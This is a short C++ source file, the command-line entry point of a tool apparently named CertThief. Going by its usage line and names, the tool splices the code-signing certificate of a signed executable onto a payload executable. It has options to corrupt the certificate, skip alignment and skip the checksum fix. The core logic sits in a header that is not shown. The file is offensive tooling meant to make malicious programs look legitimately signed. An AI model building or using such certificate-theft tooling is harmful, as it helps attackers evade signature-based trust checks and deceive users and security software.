#include "CertThief.h"
#include <vector>
#include <string>

int main(int argc, char** argv)
{
	CCertThief Splicer;
	std::vector<std::string> Args;

	for (int i = 1; i < argc; i++)
	{
		std::string Arg = argv[i];
		if (Arg == "--corrupt")
			Splicer.CorruptCert(true);
		else if (Arg == "--no-align")
			Splicer.AlignCert(false);
		else if (Arg == "--no-checksum")
			Splicer.FixChecksum(false);
		else
			Args.push_back(Arg);
	}

	bool status = Args.size() >= 3;
	if (status)
	{
		status = Splicer.Run(Args[0].c_str(), Args[1].c_str(), Args[2].c_str());
	}
	else
	{
		printf("usage: %s signed.exe payload.exe out.exe [--corrupt] [--no-align] [--no-checksum]\n", argv[0]);
	}

	return status ? 0 : 1;
}
